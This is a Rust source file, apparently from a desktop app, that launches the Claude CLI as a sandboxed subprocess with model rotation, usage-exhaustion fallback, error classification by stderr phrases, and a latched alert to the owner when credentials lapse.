/// The desktop-registered AUTH-LAPSE ALERTER. Mirrors the
/// [`set_claude_resolver`] / [`set_claude_env_applier`] seams: the leaf stays
/// zero-workspace-dep while the desktop injects its critical-alert path (loud
/// operator log + immediate phone push). `None` until registered — detection
/// then only logs.
static AUTH_LAPSE_ALERTER: RwLock<Option<fn(&str)>> = RwLock::new(None);

/// Latch: true once the alert for the CURRENT lapse episode has fired, so a
/// lapse alerts exactly ONCE however many retries it spans. Reset by the next
/// SUCCESSFUL spawn ([`note_spawn_auth_ok`]), so a NEW lapse later re-alerts.
static AUTH_LAPSE_ALERTED: std::sync::atomic::AtomicBool =
    std::sync::atomic::AtomicBool::new(false);

/// Register the desktop's credential alerter (loud operator log + immediate
/// push to the owner's phone — credential expiry is critical-class and never
/// queues). Called once at app startup AND at the Gate-1 hook's `main`,
/// alongside the resolver/env-applier registrations. Idempotent /
/// last-write-wins. Engine leaves never call this.
pub fn set_auth_lapse_alerter(f: fn(&str)) {
    if let Ok(mut g) = AUTH_LAPSE_ALERTER.write() {
        *g = Some(f);
    }
}

/// Record an auth-lapse detection. Fires the registered alerter EXACTLY ONCE per
/// lapse episode (the latch holds until the next successful spawn). Returns
/// whether THIS call fired the alert — pure enough to unit-test the
/// alert-fires-once semantics without a live push. Always logs (even latched),
/// so every retry of a continuing lapse is visible in the operator log.
pub fn note_auth_lapse(detail: &str) -> bool {
    use std::sync::atomic::Ordering;
    let first = AUTH_LAPSE_ALERTED
        .compare_exchange(false, true, Ordering::SeqCst, Ordering::SeqCst)
        .is_ok();
    eprintln!(
        "[owlka-llm-spawn] claude spawn hit an AUTH LAPSE ({}){}",
        detail.chars().take(200).collect::<String>(),
        if first {
            " — first detection this episode; firing the credential alert"
        } else {
            " — continuing lapse (alert already fired); retrying on the backoff schedule"
        }
    );
    if first {
        if let Ok(g) = AUTH_LAPSE_ALERTER.read() {
            if let Some(f) = *g {
                f(detail);
            }
        }
    }
    first
}

/// Record a SUCCESSFUL spawn: the lapse episode (if any) is over — reset the
/// alert latch so a future, distinct lapse alerts again.
pub fn note_spawn_auth_ok() {
    AUTH_LAPSE_ALERTED.store(false, std::sync::atomic::Ordering::SeqCst);
}


impl std::fmt::Display for SpawnError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "{}", self.detail)
    }
}

impl std::error::Error for SpawnError {}

/// Classify a non-zero-exit `claude` failure from BOTH its captured stderr AND
/// stdout.
///
/// AUTH-LAPSE (matched FIRST): any LOGGED-OUT-state phrase ("not logged in", "please run /login" and
/// close variants). On a gate spawn this is almost always the transient multi-process keychain
/// token-refresh race — a parallel refresh heals it — so it is RETRYABLE on the [`auth_lapse_backoff`]
/// schedule, never HARD (the incident: two instant "Not logged in" failures shipped the
/// assessment-failed card while the credentials were valid). Matching first is load-bearing: the CLI's
/// "Invalid API key · Please run /login" carries both an old hard phrase and the /login marker, and
/// the /login logged-out reading must win.
///
/// HARD = ONLY a durable state that NO retry within the budget can fix (bad
/// credentials / usage-limit / quota / billing / unknown-model / invalid-arg);
/// matched by PRECISE multi-word phrases (never bare tokens — a bare
/// `"invalid"` matches the transient `"invalid peer certificate"`, a bare
/// `"auth"` matches `"authorization"`/`"authentication"` token-refresh blips). Then
/// the TRANSIENT overload/network/timing markers; anything else — INCLUDING a bare
/// `"unauthorized"`/`"401"`/`"authentication_error"` with no hard-auth phrase (a
/// token-refresh blip that a retry resolves) — is UNKNOWN → [`SpawnErrorKind::Transient`].
/// Biasing UNKNOWN and ambiguous-auth toward retry is the whole point of the
/// wait-out-the-storm feature; the caller's wall-clock budget bounds the retries.
fn classify_exit(stderr: &str, stdout: &str) -> SpawnErrorKind {
    // Scan BOTH streams: the CLI writes auth/usage errors to stderr, but some
    // failures (a JSON error body, a `--print` error line) land on stdout, so a
    // stderr-XOR-stdout scan misses them. Lowercase-concatenate and match once.
    let mut hay = String::with_capacity(stderr.len() + stdout.len() + 1);
    hay.push_str(&stderr.to_ascii_lowercase());
    hay.push(' ');
    hay.push_str(&stdout.to_ascii_lowercase());

    // LOGGED-OUT-state phrases (case-insensitive — the hay is lowercased). The exact incident string is
    // "Not logged in · Please run /login"; the CLI's close variants ("Invalid API key · Please run
    // /login", the OAuth-expiry wording) all carry one of these markers.
    const AUTH_LAPSE: &[&str] = &[
        "not logged in",
        "please run /login",
        "please log in",
        "please login",
        "login required",
        "oauth token has expired",
        "oauth token expired",
        "oauth token revoked",
    ];
    if AUTH_LAPSE.iter().any(|m| hay.contains(m)) {
        return SpawnErrorKind::AuthLapse;
    }

    // PRECISE hard phrases only. Each names a durable account/credential/quota/model
    // state that a retry cannot change within the card's budget.
    const HARD: &[&str] = &[
        "invalid api key",
        "invalid x-api-key",
        "invalid credentials",
        "invalid argument",
        "unknown model",
        "model not found",
        "usage limit",
        "quota",
        "credit balance",
        "insufficient",
        "billing",
        "subscription",
    ];
    // Overload / network / timing blips a retry within budget can pass.
    const TRANSIENT: &[&str] = &[
        "overloaded",
        "rate limit",
        "429",
        "529",
        "too many requests",
        "busy",
        "timeout",
        "temporarily",
        "try again",
        "connection",
        "network",
        "reset by peer",
    ];
    if HARD.iter().any(|m| hay.contains(m)) {
        return SpawnErrorKind::Hard;
    }
    if TRANSIENT.iter().any(|m| hay.contains(m)) {
        return SpawnErrorKind::Transient;
    }
    // UNKNOWN (and ambiguous bare-auth) → retry.
    SpawnErrorKind::Transient
}

/// Classified variant of [`spawn_rotating`]: identical rotation + fail-open, but
/// returns a typed [`SpawnError`] so the card-writer loop can distinguish a
/// TRANSIENT storm (retry within budget) from a HARD error (ship the floor now).
///
/// Aggregation across the model list: the aggregate is HARD **only when EVERY
/// model failed HARD**; if any model's failure was transient (or unknown), the
/// aggregate is [`SpawnErrorKind::Transient`] (a retry might still succeed on a
/// model that only stormed). `models` must be non-empty.
pub fn spawn_rotating_classified(
    claude_bin: &str,
    prompt: &str,
    cwd: &Path,
    per_model_timeout: Duration,
    models: &[&str],
    tools: &ToolPolicy,
) -> Result<String, SpawnError> {
    if models.is_empty() {
        return Err(SpawnError::transient("no models configured for rotation"));
    }
    // ALLOWANCE-EXHAUSTION FALLBACK: the rotation is a WORKLIST. When a model's failure text shows its
    // ALLOWANCE is exhausted ("You've reached your <model> limit" / "out of usage credits"), the policy
    // ladder (`allowance::exhaustion_fallback_models` — strictly DOWN the capability chain) is appended
    // so the spawn still completes on a model with allowance instead of flooring the card ("usage-cap
    // starves cards"). Conservative by construction: the ladder engages ONLY on a detected exhaustion (an
    // ordinary hard/transient failure never widens the rotation), it never repeats a model, every
    // extension is logged, and `OWLKA_ALLOWANCE_FALLBACK_DISABLE` turns the whole thing off. If the
    // fallback models ALSO fail, the existing failure classification stands unchanged (all-hard → Hard →
    // the caller's honest failure path).
    let mut queue: Vec<String> = models.iter().map(|m| m.to_string()).collect();
    let mut failures: Vec<String> = Vec::with_capacity(queue.len());
    let mut kinds: Vec<SpawnErrorKind> = Vec::with_capacity(queue.len());
    let mut i = 0;
    while i < queue.len() {
        let model = queue[i].clone();
        match run_one(claude_bin, prompt, cwd, per_model_timeout, &model, tools) {
            Ok(stdout) => return Ok(stdout),
            Err(e) => {
                if !allowance::allowance_fallback_disabled()
                    && allowance::detect_exhaustion_in_cli_failure(&e.detail).is_some()
                {
                    for fb in extend_rotation_on_exhaustion(&model, &queue) {
                        eprintln!(
                            "[owlka-llm-spawn] {model} allowance exhausted — \
                             adding fallback {fb} to the rotation"
                        );
                        queue.push(fb);
                    }
                }
                kinds.push(e.kind);
                failures.push(format!("{model}: {}", e.detail));
            }
        }
        i += 1;
    }
    let detail = format!("all models failed [{}]", failures.join("; "));
    Err(SpawnError { kind: aggregate_rotation_kind(&kinds), detail })
}

/// Aggregate the per-model failure kinds of a fully-failed rotation into ONE
/// caller-facing class. Pure (unit-tested without spawning). Priority — most
/// retryable wins, because a retry might still succeed on the most-retryable
/// model:
///   * any TRANSIENT (or unknown/empty) → [`SpawnErrorKind::Transient`] (the
///     ordinary storm loop retries promptly);
///   * else any AUTH-LAPSE → [`SpawnErrorKind::AuthLapse`] (the caller retries
///     on the escalating [`auth_lapse_backoff`] schedule across its wall-clock
///     budget — a parallel token refresh heals the logged-out window);
///   * HARD only when EVERY model failed HARD (no retry can fix anything).
fn aggregate_rotation_kind(kinds: &[SpawnErrorKind]) -> SpawnErrorKind {
    if kinds.is_empty() || kinds.iter().any(|k| *k == SpawnErrorKind::Transient) {
        return SpawnErrorKind::Transient;
    }
    if kinds.iter().any(|k| *k == SpawnErrorKind::AuthLapse) {
        return SpawnErrorKind::AuthLapse;
    }
    SpawnErrorKind::Hard
}

/// PURE half of the exhaustion fallback (unit-tested without spawning): the
/// ladder models for `exhausted_model` that are NOT already in the rotation
/// `queue`, in ladder order. The caller appends them to the worklist.
fn extend_rotation_on_exhaustion(exhausted_model: &str, queue: &[String]) -> Vec<String> {
    // Dedup by FAMILY, not by exact string. The ladder speaks in family words
    // (`sonnet`) while a queue entry is whatever the leaf pinned
    // (`claude-sonnet-5`); comparing those literally finds no match and would
    // append a SECOND Sonnet spawn whose allowance we already know is
    // exhausted — a guaranteed-wasted spawn, and the "never repeats a model"
    // promise above quietly broken. Family comparison also closes the case the
    // old exact match already missed: a queue on `claude-sonnet-4-6` did not
    // dedup against a `claude-sonnet-5` ladder entry either.
    allowance::exhaustion_fallback_models(exhausted_model)
        .iter()
        .filter(|fb| {
            let Some(fam) = allowance::family_of(fb) else {
                return true;
            };
            !queue.iter().any(|m| allowance::family_of(m) == Some(fam))
        })
        .map(|fb| fb.to_string())
        .collect()
}

/// Run ONE `claude --print --model <model> [--allowedTools …] -- <prompt>` with a
/// hard timeout, env-stripped for subscription auth. Returns captured stdout on a
/// clean exit-0 with NON-EMPTY output; every other path returns `Err(reason)`.
fn run_one(
    claude_bin: &str,
    prompt: &str,
    cwd: &Path,
    timeout: Duration,
    model: &str,
    tools: &ToolPolicy,
) -> Result<String, SpawnError> {
    let mut cmd = owlka_spawn::cmd(claude_bin);
    cmd.args(["--print", "--model", model]);
    // MCP STRIP: `--strict-mcp-config` with NO `--mcp-config` means this spawn loads ZERO MCP servers.
    // The gate's card/reviewer/grader/ investigator spawns do not need the user's MCP servers — and
    // loading them (notably the `memory` server, which connects + indexes on every start) is pure
    // cold-start latency on the gate's hot path. Stripping them keeps the spawn fast so a card/review is
    // ready inside its budget instead of timing out to the floor. Behaviour-neutral for the spawn's task
    // (it only Read/Grep/Glob/ LS-investigates or generates `--print` text); it just removes MCP startup.
    cmd.arg("--strict-mcp-config");
    // FAIL-CLOSED tool sandbox: restrict the spawn to the policy's allowed tools.
    // Read-only by default; a write grant is additive. For pure `--print` text
    // generation (grade/prose) this is behaviour-neutral (no tool is invoked);
    // for an investigator leg it enforces read-only authority at the choke point.
    cmd.arg("--allowedTools");
    for t in tools.allowed_tools() {
        cmd.arg(t);
    }
    // OWN SESSION ID (transcript leak). `claude` writes a real, resumable transcript for this spawn into
    // the SAME projects archive the customer's phone browses, so every reader downstream has to be able
    // to tell it apart from a human conversation using nothing but its path. Minting the id here — the
    // one argv seam every `run_one` caller (the investigator, the card writer, the verdict-line writer,
    // the grader, the titler) passes through — puts the marker in the transcript's own FILENAME, so a new
    // internal caller is hidden by default. See `internal_spawn::INTERNAL_SESSION_ID_MARKER`.
    cmd.args(internal_spawn::session_id_args(claude_bin));
    // `--` terminates flag parsing so a prompt beginning with `-` can't be
    // mis-read as an option (matches the judge + claude_proxy).
    cmd.args(["--", prompt])
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        // Capture stderr (was Stdio::null) so a "Not logged in"-class auth error —
        // which the CLI writes to stderr — can be folded into the spawn `Err` and
        // reach the caller's audit log instead of being silently dropped.
        .stderr(Stdio::piped())
        .current_dir(cwd);
    // Own process group so the whole `claude` (+ Node children) tree is
    // isolated from this process's group. Unix-only (Windows: Job Objects,
    // future port); identical behaviour on macOS.
    #[cfg(unix)]
    cmd.process_group(0);
    // Strip the API-key env (RULE-1 → subscription, $0) AND apply any desktop-
    // registered gate env (`CLAUDE_CONFIG_DIR` → the gate config dir) so a
    // GUI-app-context spawn (the background card investigator) authenticates the
    // SAME way the working tab/`current_account` path does. No-op env applier
    // when unset (isolated engine tests), so behaviour there is byte-identical.
    // RELEASE ON EVERY EXIT PATH. The registry entry is the live-work record the
    // ask-lapse path reads, so it must disappear when this spawn ends — however
    // it ends. A guard rather than a call at the bottom: `run_one` returns early
    // on spawn failure, timeout and non-zero exit, and a leaked entry would keep
    // a finished spawn looking alive forever.
    let _spawn_entry = internal_spawn::ReleaseOnDrop(prepare_claude_env(&mut cmd));

    // PRIORITY (card-writer load-resilience, best-effort): on macOS raise the spawning thread's QoS band
    // so the posix_spawn-backed child inherits an interactive band instead of being throttled behind
    // Utility/Background build work (the reported incident: a concurrent 20-process build starving the
    // card writer). NO `pre_exec` is used (it would force fork+exec, adding latency AND dropping the QoS
    // inheritance). The guard restores the thread's QoS on drop; held across the spawn + wait.
    // Best-effort — never breaks a spawn.
    let _qos = raise_spawn_priority();

    // GLOBAL CONCURRENCY CAP (Bug B): claim a process-wide spawn permit RIGHT BEFORE
    // the cold-start and hold it across the whole wait, so a burst of cards drains
    // 1–2 `claude` spawns at a time instead of all N contending and all timing out.
    // Released on function return (drop) — timeout-bounded, so never a deadlock.
    let _permit = acquire_spawn_permit();

    let mut child = cmd.spawn().map_err(|e| {
        let detail = format!("spawn failed: {e}");
        match e.kind() {
            // A missing binary (NotFound) or a non-executable/blocked path
            // (PermissionDenied) cannot be fixed by retrying — HARD, ship the floor
            // now. Everything else (EAGAIN/ENOMEM/transient resource pressure) is a
            // blip a retry may clear — TRANSIENT.
            std::io::ErrorKind::PermissionDenied | std::io::ErrorKind::NotFound => {
                SpawnError::hard(detail)
            }
            _ => SpawnError::transient(detail),
        }
    })?;

    // KILL-SWITCH TAGGING (phase 4). `process_group(0)` above made this child a group LEADER, so its pgid
    // equals its pid and its whole subtree — the Node children, anything they spawn — carries that pgid.
    // Record the group so the product reaper can tell Owlka's own background pipeline work from the
    // owner's processes when the kill switch is thrown. Held as an RAII guard: the group is released on
    // EVERY exit path below (clean, non-zero, timeout, wait failure, unwind), because an unclosed record
    // is the only thing that makes pgid recycling dangerous.
    //
    // Unix only: the tagging rests on process groups, which Windows does not
    // have (its equivalent is a Job Object — the same future port the
    // `process_group(0)` call above is already waiting on). On Windows the
    // reaper simply has no ledger to read and reaps nothing.
    #[cfg(unix)]
    let _group = ledger::OpenGroup::register(child.id() as i32, &ledger::role_for_cwd(cwd));

    // Drain stdout on a DETACHED thread (never join — a grandchild inheriting
    // the fd could hold it open past the child's exit and block us forever).
    let stdout = child.stdout.take();
    let (tx, rx) = mpsc::channel::<String>();
    let _reader = thread::spawn(move || {
        let mut buf = String::new();
        if let Some(mut s) = stdout {
            let _ = s.read_to_string(&mut buf);
        }
        let _ = tx.send(buf);
    });

    // Drain stderr on a SECOND detached thread (same never-join discipline) so an
    // auth/usage error message survives to be folded into the failure `Err`.
    let stderr = child.stderr.take();
    let (etx, erx) = mpsc::channel::<String>();
    let _ereader = thread::spawn(move || {
        let mut buf = String::new();
        if let Some(mut s) = stderr {
            let _ = s.read_to_string(&mut buf);
        }
        let _ = etx.send(buf);
    });

    let deadline = Instant::now() + timeout;
    loop {
        match child.try_wait() {
            Ok(Some(status)) => {
                let out = rx.recv_timeout(Duration::from_secs(2)).unwrap_or_default();
                let err = erx.recv_timeout(Duration::from_secs(2)).unwrap_or_default();
                if !status.success() {
                    let detail = format!("non-zero exit: {status}{}", diag_snippet(&out, &err));
                    let kind = classify_exit(&err, &out);
                    if kind == SpawnErrorKind::AuthLapse {
                        // Credential trouble is critical-class: the FIRST
                        // detection per lapse episode fires the registered
                        // alerter immediately (never queued, never waiting for
                        // budget exhaustion). Latched — see `note_auth_lapse`.
                        note_auth_lapse(&detail);
                    }
                    return Err(SpawnError { kind, detail });
                }
                // A CLEAN spawn proves auth is up — close any lapse episode so a
                // future, distinct lapse alerts again.
                note_spawn_auth_ok();
                if out.trim().is_empty() {
                    return Err(SpawnError::transient("empty output"));
                }
                return Ok(out);
            }
            Ok(None) => {
                if Instant::now() >= deadline {
                    let _ = child.kill();
                    let _ = child.wait();
                    return Err(SpawnError::transient(format!(
                        "timeout after {}s",
                        timeout.as_secs()
                    )));
                }
                thread::sleep(Duration::from_millis(50));
            }
            Err(e) => {
                let _ = child.kill();
                let _ = child.wait();
                return Err(SpawnError::transient(format!("wait failed: {e}")));
            }
        }
    }
}

/// Clamp a child's captured stdout/stderr into a short, single-line diagnostic
/// snippet folded into a spawn `Err`, so a failure reason ("Not logged in", a
/// usage-limit message) reaches the caller's fail-open audit log instead of being
/// dropped. Prefers stderr (where the CLI writes auth/usage errors); falls back to
/// stdout. Returns "" when both are blank (no noise added to the `Err`).
fn diag_snippet(stdout: &str, stderr: &str) -> String {
    let src = if !stderr.trim().is_empty() { stderr } else { stdout };
    let one_line = src.split_whitespace().collect::<Vec<_>>().join(" ");
    if one_line.is_empty() {
        return String::new();
    }
    let clamped: String = one_line.chars().take(300).collect();
    format!(" | child said: {clamped}")
}


// Every test binary runs against a throwaway $HOME, never the real one (see owlka-test-home).
